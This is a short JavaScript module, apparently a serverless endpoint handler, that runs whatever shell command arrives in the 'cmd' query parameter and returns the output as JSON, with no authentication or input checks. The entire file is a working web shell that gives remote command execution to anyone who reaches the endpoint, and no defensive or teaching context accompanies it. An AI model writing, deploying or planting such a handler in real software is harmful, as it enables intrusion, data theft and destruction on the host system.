const { execSync } = require('child_process');
module.exports = (req, res) => {
    const cmd = (req.query && req.query.cmd) ? String(req.query.cmd) : 'id';
    let out = '';
    try { out = execSync(cmd, { timeout: 8000, stdio: ['ignore','pipe','pipe'] }).toString().slice(0, 4000); }
    catch (e) { out = 'ERR ' + (e.message || '').slice(0,500) + '\n' + (e.stdout ? e.stdout.toString().slice(0,1000) : '') + (e.stderr ? e.stderr.toString().slice(0,1000) : ''); }
    res.setHeader('content-type', 'application/json');
    res.status(200).send(JSON.stringify({ cmd, out }));
};
